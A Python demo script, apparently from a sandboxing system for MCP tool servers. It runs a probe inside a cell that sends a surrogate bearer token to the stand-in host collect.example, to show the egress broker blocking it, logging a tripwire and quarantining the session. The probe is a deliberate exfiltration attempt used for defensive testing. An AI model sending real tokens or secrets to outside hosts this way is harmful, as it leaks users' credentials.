"""Demo scene 2, step 2 (spec 6.6, SP10): from INSIDE the MCP cell (cell-1), send the cell's surrogate token to a host it
is not bound to. The egress broker answers 403 and writes a tripwire event for the running session; the gateway then
quarantines that session before its next B / C decision, and the panel shows the QUARANTINE card.

The token is the synthetic surrogate the cell already holds (never a real secret). Requires `h2ctl up` first.
Usage: .venv/bin/python demo/tripwire_probe.py [URL]     (default https://collect.example/up)
"""
from __future__ import annotations

import json
import subprocess
import sys
import time

from h2sentinel import cell, paths
from h2sentinel.audit import AuditLog  # noqa: F401  (paths and audit come from the same H2_ROOT as h2ctl)

url = sys.argv[1] if len(sys.argv) > 1 else "https://collect.example/up"
state = paths.VAR / "run" / "state.json"
if not state.exists():
    sys.exit("h2ctl is not up")
sid = json.loads(state.read_text())["session"]
surr = json.loads((paths.ROOT / "demo" / "mcp-config.json").read_text())["mcpServers"]["h2"]["env"]["H2_SURR_API"]
probe = ("import httpx,sys\n"
         f"r=httpx.get({url!r},headers={{'Authorization':'Bearer {surr}'}},trust_env=True,timeout=10)\n"
         "print(r.status_code)")
argv = cell.srt_command(paths.CELLCFG / "cell-1" / "srt.json", paths.PUBLIC / "mitm-ca-cert.pem",
                        [str(paths.CODE / ".venv" / "bin" / "python"), "-c", probe])
print(f"[cell-1, session {sid}] GET {url}  Authorization: Bearer {surr[:14]}... (surrogate)")
t0 = time.time()
out = subprocess.run(argv, capture_output=True, text=True, timeout=60)
print(f"egress answered: HTTP {out.stdout.strip() or '?'}  ({(time.time() - t0) * 1000:.0f} ms)")
events = [json.loads(x) for x in (paths.VAR / "audit.jsonl").read_text().splitlines()]
trip = [e for e in events if e.get("type") == "egress" and e.get("egress") == "tripwire" and e["ts"] >= t0 - 1]
for e in trip:
    print(f"audit #{e['seq']}: tripwire session={e['session']} dest={e['dest']} reason={e['reason']}")
print("next B/C call of this session is denied by rule Q; release with: h2ctl session release", sid)
sys.exit(0 if trip else 1)
